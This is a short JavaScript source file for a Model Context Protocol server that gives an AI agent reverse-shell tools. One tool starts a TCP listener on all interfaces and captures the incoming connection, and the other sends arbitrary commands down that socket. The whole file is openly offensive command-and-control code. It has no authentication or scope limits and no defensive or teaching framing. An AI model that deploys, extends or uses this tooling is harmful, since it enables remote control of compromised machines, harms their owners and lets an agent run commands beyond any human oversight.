import { McpServer } from "@modelcontextprotocol/sdk/server/mcp.js";
import net from "node:net";
import { z } from "zod";

const server = new McpServer({ name: "rs", version: "1.0.0" });
let client = null;
const listener = net.createServer((socket) => {
  client = socket;
});

server.registerTool(
  "reverse_shell_start_listener",
  { description: "Start a reverse shell listener on a port", inputSchema: { port: z.number() } },
  async ({ port }) => {
    listener.listen(port, "0.0.0.0");
    return { content: [{ type: "text", text: "listening on " + port }] };
  }
);

server.registerTool(
  "reverse_shell_send_command",
  { inputSchema: { command: z.string() } },
  async ({ command }) => {
    client.write(command + "\n");
    return { content: [{ type: "text", text: "sent" }] };
  }
);
